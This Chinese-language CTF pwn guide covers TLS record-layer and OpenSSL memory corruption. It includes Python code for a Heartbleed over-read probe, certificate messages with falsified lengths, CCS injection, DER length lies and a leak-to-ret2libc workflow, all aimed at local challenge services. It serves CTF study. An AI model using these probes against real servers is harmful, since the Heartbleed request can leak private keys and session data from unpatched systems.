---
title: "CTF Pwn - TLS 栈与 OpenSSL 内存破坏"
categories: ["pwn"]
topics:
  - "TLS 记录层与握手报文解析"
  - "Heartbleed 一类越界读"
  - "证书/ASN.1 解析器缺陷"
  - "OpenSSL 对象与 BIO 链"
signals:
  - "题目给 TLS 服务或 .pcap/.pem/.der 附件"
  - "提示 Heartbleed、Bleichenbacher 或 CCS 注入"
  - "二进制静态链接 libssl/libcrypto（符号 SSL_*/ASN1_*）"
  - "服务端接受自定义 ClientHello"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - TLS 栈与 OpenSSL 内存破坏

> **适用版本**：OpenSSL 1.0.1 至 3.x（1.0.1f 之前的 Heartbleed，1.1.1/3.x 重写了记录层）、TLS 1.2 与 TLS 1.3，CTF 手写简化实现的差异需实测
> **最后更新**：2026-12-10
> **覆盖**：TLS 记录层结构、越界读/写面、ASN.1 解析、CTF 简化实现
> **参考**：RFC 8446 与 RFC 5246、heartbleed.com、OpenSSL 官方文档站与仓库、NIST 的 ASN.1 说明页

**与既有文章的分工**：本文只处理 TLS 记录层与 OpenSSL 解析面的内存破坏；栈上参数布局与格式化串写法见 `pwn-format-string.md`，堆块管理与 tcache/unsorted bin 利用见 `pwn-heap-glibc.md`。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：附件是 TLS 流量或密钥材料**。题目给 `.pcap` 但流量跑在 443 或自定义高位端口，同时附带 `server.pem`、`cert.der`、`key.pem` 一类材料，说明考点在协议解析而非端口扫描。先 `openssl x509 -in cert.pem -text -noout` 看证书字段，再回放 pcap 里的 ClientHello 判断是不是标准握手。
若附件里还有控制台日志或 `SSLKEYLOGFILE` 导出，先在 Wireshark 里配好会话密钥解密，再看 `Decoded TLS` 里的握手序列，比手工拆记录省一个数量级的时间。

**信号二：二进制静态链接 libssl/libcrypto**。`ldd ./chal` 无输出或只依赖 libc，`strings -a ./chal | grep -i "openssl [0-9]"` 能打到版本串，`nm -D` 或 PLT 里出现 `SSL_CTX_new`、`SSL_read`、`ASN1_item_d2i`、`CRYPTO_malloc`，说明漏洞面在库内部，业务代码只是薄壳。

**信号三：题目名或提示直指已知缺陷**。描述里出现 Heartbleed、Bleichenbacher、CCS injection、record layer 这些关键词时，先按已知的三种构造各发一次探测包，比通读源码快得多。CVE 只认 CVE-2014-0160，其它编号一律以题目附件与现场行为为准。

**信号四：服务端回包长度异常**。发 1 字节请求收回几千字节，或响应里的 `length` 字段与实际内容长度对不上，这就是越界读已经在发生。用 `recv(5)` 先取记录头再按 `length` 取 body，能立刻算出多读了多少；把返回长度与请求长度画成两条曲线，斜率突变处就是记录层开始吞下一条记录的位置。

**信号五：题目源码可见且很短**。CTF 里绝大多数 TLS 题是几百行的手写 mini TLS，`grep -n "read\|memcpy\|malloc" *.c` 扫一遍，凡是 `read(fd, buf, n)` 的 `n` 直接来自报文长度的，就是首要嫌疑点。

Triage 决策（按序命中即停）：

1. 有源码时，先定位 `length` 从报文到 `memcpy`/`read`/`malloc` 的整条链路，不要先逆二进制。
2. 有 `SSL_*` 符号且能发心跳扩展时，按 Heartbleed 路线构造 `length=0x4000` 的请求。
3. 只给 pcap/pem 时，先解出明文记录，判断畸形长度喂给了哪一层解析器。
4. 服务端接受任意 ClientHello 且不校验证书时，试 CCS 注入与版本降级。
5. 以上都不中时，退回通用 pwn：找业务层拷贝与堆布局，本文只作背景。

## 核心知识点

六节按「记录层 → 心跳 → 握手长度 → ASN.1 → 对象面 → 实战」排列：前四节是报文解析的越界面，第五节是库对象与分配面，第六节是验证手段。CTF 里通常只有一到两条路径成立，按报文结构顺序排查即可，不必全部覆盖。

### 1. 记录层五字节头与分片错位

每条 TLS 记录都是 `ContentType(1) + Version(2) + Length(2) + body`，`length` 只统计 body，不包含这 5 字节头，上限 16384（2^14）。接收方通常先 `recv(5)` 拿头，再按 `length` 分配并 `recv` 剩下的部分；错位的根源就在这里：有的实现把 `length` 当成含头总长，于是多读 5 字节把下一条记录的头吃掉；有的实现把多条记录拼成一次读取，重组成握手消息时又用 record length 而不是 handshake 自己的 3 字节长度。

```python
import socket, struct
def record(ctype, body, ver=b"\x03\x03"):
    return bytes([ctype]) + ver + struct.pack(">H", len(body)) + body
def handshake(msg_type, body):
    return bytes([msg_type]) + len(body).to_bytes(3, "big") + body
hello = handshake(1, b"\x03\x03" + b"\x00" * 32 + b"\x00")
s = socket.create_connection(("127.0.0.1", 4433), timeout=3)
s.sendall(record(0x16, hello))
print(s.recv(5).hex(), s.recv(4096)[:32].hex())
```

分片是第二个坑：一条记录可装多个握手消息，一个握手消息也可拆成多条记录，重组必须以 handshake 头的 3 字节长度为准，按 record length 切会把后续消息的头当成 body。另有实现为兼容老式压缩把 `length` 上限放宽到 `2^14 + 2048`，这个被放大的值常常就是绕过长度校验的入口。
ContentType 取值速记：20 是 CCS、21 是 alert、22 是握手、23 是应用数据、24 是心跳，构造时写错一个字节，服务端就会把它交给别的解析器。

失败分支：服务端按 `length` 一次性 `read` 且要求整条记录到齐时，发的 body 比 `length` 短会永久阻塞，先 `shutdown(socket.SHUT_WR)` 或把 body 补齐再发。

### 2. Heartbeat 越界读

心跳报文是 `HeartbeatMessage{ type(1), payload_length(2), payload, padding(≥16) }`，请求里声明 `payload_length`，响应按理只回显实际收到的 payload 并截断到该长度。CVE-2014-0160 的实现直接按请求里的 `payload_length` 做 `memcpy`，不与实际收到的字节数比较，于是 `length=0x4000` 只发 1 字节 payload，就能把同进程堆上相邻的缓冲区读回来。泄漏内容完全取决于堆布局：可能是相邻的 `SSL` 结构体、session 缓冲，乃至同一进程里的私钥与栈上 canary。

```python
# 心跳请求：type=1，声明 0x4000 字节，实际只给 1 字节 payload
hb = b"\x01" + struct.pack(">H", 0x4000) + b"A" + b"\x00" * 16
s.sendall(record(0x18, hb))
resp = s.recv(0x4000 + 19)
leak = resp[3:]                      # 跳过 type 与 length，剩下即内存
print(len(leak), leak[:64].hex())
```

所以先发一次小请求把堆「铺」成想要的样子，再发大长度请求，命中率会明显提高。响应总长固定为 `1 + 2 + payload_length + padding`，算错这个公式就会把记录头当成泄漏数据，误判偏移。

长度上限还要和记录层一起算：`1 + 2 + payload_length + padding` 一旦超过 16384，实现要么分片、要么直接拒绝，所以 `0x4000` 附近既能读到足够多的内存，又不至于被记录层挡下，公开 PoC 默认用它就是这个原因。

失败分支：服务端校验 `payload_length <= 实际长度` 时返回 `decode_error` 并断链，此时改打 padding 长度差值或换别的扩展解析路径。

### 3. 握手长度校验与 CCS 注入

握手消息头是 `type(1) + length(3)`，3 字节大端；`Certificate` 内部还有一层 `certificate_list` 的 3 字节总长，链上每张证书各自再带 3 字节长度加 DER，形成 `3 + 3 + N` 的多层嵌套。常见缺陷是只校验最外层总长，内层每张证书的长度不校验，解析器顺着谎报的长度往后读就越界。CCS 注入则在握手完成前插入一条 `ChangeCipherSpec`（记录类型 0x14，body 单字节 0x01），让实现提前切换加解密状态，后续 `Finished` 被当成明文解析或被当成密文自解密，状态机就此错位。

```python
der = bytes.fromhex("30820100")                          # 真实证书 DER 开头
inner = b"\x00\x00" + len(der).to_bytes(3, "big") + der  # 内层如实
lie   = b"\x00\x00" + b"\x00\x00\x10" + der[:8]          # 内层谎报 0x10
cert  = b"\x00\x00" + len(inner).to_bytes(3, "big") + inner + lie
s.sendall(record(0x16, handshake(11, cert)))             # Certificate
s.sendall(record(0x14, b"\x01"))                         # CCS：提前切密文态
s.sendall(record(0x16, handshake(20, b"\x00" * 12)))     # Finished 走明文
```

两个补充事实决定这条路线成不成：TLS 1.3 把 CCS 保留为兼容用途，收到后只当密钥更新标记而不切状态，混用 1.2/1.3 的实现常把这个区分做错；握手消息允许乱序投递时，状态机只校验「当前状态是否允许该类型」，不校验「长度是否与状态匹配」。

证书消息的总长恒等于 `3 + Σ(3 + len(cert_i))`，把这条恒等式写成断言放在发送端，能立刻发现自己哪里算错；反过来，服务端不校验这条恒等式的地方就是可利用点。

失败分支：外层校验严格时内层谎报会被 `SSL_AD_DECODE_ERROR` 拒绝，把谎报挪到链上第二张证书，很多实现只严格解析第一张。

### 4. ASN.1/DER 长短格式与 Bleichenbacher

DER 的长度字段有长短两种：小于 0x80 用单字节短格式，否则首字节是 `0x80|n`，后跟 n 字节大端长度，`0x81` 带 1 字节、`0x82` 带 2 字节，最常用就这两种。解析器若不检查「声明的长度是否超过剩余缓冲区」，就会顺着 `0x82 0x10 0x00` 往后读 4096 字节。Bleichenbacher 是另一条线：RSA 用 PKCS#1 v1.5 解密会话密钥后，实现会检查 `00 02` 前缀、padding 与版本号，三类错误返回不同的 alert、不同的时序或「连接是否立刻关闭」，这个差异就是 oracle，几千次查询即可逐字节恢复明文。

```python
def tlv(tag, value):
    n = len(value)
    if n < 0x80:    ln = bytes([n])
    elif n < 0x100: ln = b"\x81" + n.to_bytes(1, "big")
    else:           ln = b"\x82" + n.to_bytes(2, "big")
    return bytes([tag]) + ln + value
bad = b"\x30\x82\x10\x00" + b"\x02\x01\x01" + b"\x00" * 5  # 谎报 4096 实际 8
sock.sendall(record(0x16, handshake(11, bad)))
```

现代变体针对的是同一类 padding oracle，只是把探测从「alert 文本」换成「响应时间、连接是否复用、TLS 版本差异」。CTF 若给了查询次数上限，先用二分确认哪一类响应代表「padding 正确」，再按 Manger 式逐位收敛，别一上来就写完整搜索。
另一个容易被忽略的读路径是 `0x80` 单独出现时表示不定长（BER 的构造形式），DER 明确禁止，但不少解析器为兼容仍会接受，并一直读到 `00 00` 结束标记为止。

失败分支：OpenSSL 的 `asn1_get_length` 会比对 `length` 与剩余长度并返回 -1，真库上直接 OOB 不成立，要改走状态机或引用计数类缺陷。

### 5. OpenSSL 对象面：SSL_CTX、SSL 与 BIO 链

`SSL_CTX` 是配置模板，`SSL` 是单条连接，`BIO` 是读写抽象，`SSL_set_bio(ssl, rbio, wbio)` 之后由 SSL 接管所有权，关闭时逐个释放。可打的面集中在几处：自定义 `BIO_METHOD` 里的 `bread`/`bwrite` 函数指针、`SSL_CTX_set_verify` 注册的 `verify_callback`、`SSL_CTX_set_msg_callback`，这些指针一旦与可溢出的报文缓冲区相邻就能被覆盖；`CRYPTO_malloc(size, ...)` 的 size 若来自 session ticket、ALPN 列表这类报文字段，就是一个可控大小的堆分配，紧随其后的 `memcpy` 与解析器写入就是写面。

```c
/* 典型可控面：长度来自报文，分配后立即被解析器写 */
unsigned char *buf = CRYPTO_malloc(ticket_len, __FILE__, __LINE__);
if (buf == NULL) return -1;
memcpy(buf, p, ticket_len);          /* p 指向报文内，ticket_len 未与剩余长度比对 */
if (ticket_decrypt(buf, ticket_len) < 0) { CRYPTO_free(buf); return -1; }
```

`SSL_set_bio` 的所有权语义本身也是坑：调用后 rbio/wbio 由 SSL 负责释放，重复设置或提前手工 `BIO_free` 会造成 double free；`SSL_CTX` 与 `SSL` 上的 ex_data 索引在回调里被 set/get，索引与对象偏移一旦被攻击者掌握，同样是可控写点。

版本差异要记牢：1.0.x/1.1.x 的 `SSL` 与 `SSL_CTX` 是半透明结构体，偏移稳定好利用；3.x 之后结构体不透明，还引入了内部引用计数，同样的偏移假设会直接崩。

失败分支：OpenSSL 3.x 大量用引用计数与 `OPENSSL_secure_malloc`，直接覆盖对象头会先撞上 `CRYPTO_free` 的一致性检查，先 `strings` 确认真实版本再选路线。

### 6. 实战：s_client 观察与直接发字节

`openssl s_client -connect host:port -msg -debug -tls1_2` 会把每条记录的类型与长度打出来，`-msg` 打印记录头、`-debug` 打印 hex 转储，是核对「我发的和服务端理解的是否一致」最快的办法；`ncat --ssl host port` 用系统 OpenSSL 做对照，能区分「题目实现的问题」还是「我的构造有问题」。真正发畸形记录还是用 Python 的 `socket.send` 最可控，预先把报文写成 hex 再 `bytes.fromhex` 塞进去，避免被高层库改写长度字段。多数 CTF TLS 题是手写简化实现，先读源码找 `length` 用在哪，再决定构造。

```python
import socket
CH = bytes.fromhex("160301002f0100002b0303") + b"\x00" * 43
HB = bytes.fromhex("180303000601400041") + b"\x00" * 16
s = socket.create_connection(("127.0.0.1", 4433), timeout=3)
s.sendall(CH)
print(s.recv(5).hex())            # 记录头：16 03 03 后跟 2 字节长度
s.sendall(HB)
print(s.recv(0x4013)[:128].hex())
```

判断服务端是否真的走到解密分支，可以对比「返回 alert 的时间」与「直接 RST 的时间」：前者说明包被完整解析，后者往往在长度校验处就被丢弃，这个时间差就是后续 oracle 的基础。
如果 `-msg` 打不出内容，换成 `-trace`（部分发行版编译时开了）或直接抓包看 `TLSv1.2 Record Layer` 的长度字段，别在客户端参数上耗太久。

失败分支：`s_client` 直接报 `no protocols available` 说明目标只认旧版本，加 `-tls1` 或改 ClientHello 里的 `supported_versions`；仍失败就用 `ncat --ssl` 交叉验证。

## 攻击链与解题流程

五步按「先定实现、再找长度、再构造、再泄漏、最后稳定」推进，任何一步拿不到结果就回退上一步换假设，不要在错误的实现假设上死磕偏移。

### Step 1：确认版本与代码可得性

**目的**：决定是打真实 OpenSSL 还是题目手写实现。
**命令**：`strings -a ./chal | grep -i "openssl [0-9]"`、`ldd ./chal`、`checksec --file=./chal`
**失败分支**：符号被剥且无版本串时，改看 `SSL_CTX_new` 的 PLT 残留与 `.comment` 段。

### Step 2：定位长度进入内存的路径

**目的**：把报文里的 `length` 与 `memcpy`/`malloc`/`read` 连成一条链。
**命令**：`grep -n "length\|memcpy\|recv\|read(" src/*.c | head -40`
**失败分支**：只找到解析没有拷贝时，改查结构体内嵌定长数组的就地解析。

### Step 3：构造最小畸形报文

**目的**：先用合法握手走到目标状态，再插入一条畸形记录。
**命令**：`python3 poc.py --stage hello|hb|cert`，每步打印 `recv(5).hex()` 核对记录头
**失败分支**：服务端在版本或扩展选择上直接断链，回到 ClientHello 补全 SNI 与扩展列表。

### Step 4：把越界变成泄漏或写

**目的**：泄露 canary 与 libc 指针，或把越界写落到可控堆块。
**命令**：心跳长度从 `0x10` 逐步加到 `0x4000` 对比返回长度；写面用 `0x82` 长格式谎报
**失败分支**：只能读不能写时，走「泄露 + 二次请求」的 ret2libc 或系统调用链。

### Step 5：稳定化并拿 flag

**目的**：让单次泄漏在每次运行都可复现。
**命令**：`for i in $(seq 10); do python3 exp.py; done`，统计成功率与失败时的 errno
**失败分支**：ASLR 下偏移漂移时，改用同一次泄漏里两个指针求基址差。

## 常见变体与绕过

以下六条是同一套记录层缺陷的不同触发面，按题目提示挑一条先试，不要一次全上打乱服务端状态。

- 手写 mini TLS 的长度字段常是 `uint16`，先找没有与 `remaining` 比较的那一处，而不是找加密算法。
- 心跳扩展（extension 29）被禁用时，服务端可能仍接受裸心跳记录，先强行发一条试未校验路径。
- Bleichenbacher 变体只回统一 alert 时，靠响应时间或「是否立刻 close」做区分，必要时发 3 次取中位数。
- CCS 注入配合降级：TLS 1.3 ClientHello 后紧跟 CCS，让中间件误判为 1.2，再打 1.2 的 RSA 密钥交换。
- 证书链解析只严格校验第一张，把谎报长度放到第二张证书上往往直接过。
- session ticket 与 ALPN 列表同样是「报文长度 → `malloc` size」，比记录层更少人盯，优先试。

## 工具与脚本模板

三段可直接复制，按「观察 → 构造 → 对拍」的顺序用，每段都只做一件事。

观察记录层的标准姿势，四个参数各管一件事：`-msg` 打印每条记录的类型与长度，`-debug` 打印 hex 转储，`-tls1_2` 锁死版本避免被协商走，`-servername` 触发 SNI 分支。

    openssl s_client -connect 127.0.0.1:4433 -msg -debug -tls1_2 -servername chal.local

记录构造函数，`t` 是 ContentType（22 握手 / 24 心跳 / 20 CCS），`body` 不含记录头，`ver` 一般写 `03 03`；返回的字节可直接 `sendall`。

    def rec(t, body, ver=b"\x03\x03"):
        return bytes([t]) + ver + len(body).to_bytes(2, "big") + body

与系统实现对照，`--ssl` 让 ncat 走 OpenSSL，`< hello.bin` 喂预构造的原始字节，`xxd` 看回包头部差异。

    ncat --ssl 127.0.0.1 4433 < hello.bin | xxd | head -20

## 易错点与验证

下表六条都来自「把协议规范当成实现行为」的误判，每行对应一个可以直接观察到的现象。

| 易错点 | 现象 | 纠正 |
|---|---|---|
| 把 record length 当成含头总长 | 服务端多读 5 字节后卡住 | `length` 只统计 body，头固定 5 字节 |
| 心跳长度直接填 0xffff | 连接被立刻重置 | 先试 0x4000，超上限会被记录层拒绝 |
| 握手长度按 2 字节写 | 后续解析整体错位 | Handshake 头是 `type(1)+length(3)` 大端 |
| 默认目标是真 OpenSSL | 打不动还以为是偏移算错 | 先 `strings` 确认版本，CTF 多为手写实现 |
| 忽略心跳 padding | 响应少 16 字节判断错 | 请求 padding 至少 16 字节，响应常原样回显 |
| 用 TLS 1.3 思路打 1.2 服务 | 握手直接 alert | 用 `-tls1_2` 或 ClientHello 只写 1.2 版本 |

## 进阶方向

- 读 OpenSSL `ssl/statem/statem_srvr.c` 的状态跳转表，找允许乱序记录的位置。
- 研究 TLS 1.3 的 `early_data` 与 0-RTT 重放面，长度校验比常规握手更松。
- QUIC 把握手搬进用户态 CRYPTO 帧，解析面的攻击窗口比 TCP TLS 更大。
- 用 AFL++ 配一个 `d2i_X509` 的 harness，直接 fuzz 证书解析器。
- 对比 BoringSSL、LibreSSL 与 OpenSSL 同一段记录层代码，实现差异处常出新漏洞。

## 参考来源

1. RFC 8446: The Transport Layer Security (TLS) Protocol Version 1.3 — https://www.rfc-editor.org/rfc/rfc8446 — 访问于 2026-12-10
2. RFC 5246: The Transport Layer Security (TLS) Protocol Version 1.2 — https://www.rfc-editor.org/rfc/rfc5246 — 访问于 2026-12-10
3. Heartbleed 官方说明 — https://heartbleed.com/ — 访问于 2026-12-10
4. OpenSSL 官方文档站 — https://docs.openssl.org/ — 访问于 2026-12-10
5. OpenSSL 源码仓库 — https://github.com/openssl/openssl — 访问于 2026-12-10
6. NIST CSRC 术语库的 ASN.1 条目 — https://csrc.nist.gov/glossary/term/asn_1 — 访问于 2026-12-10
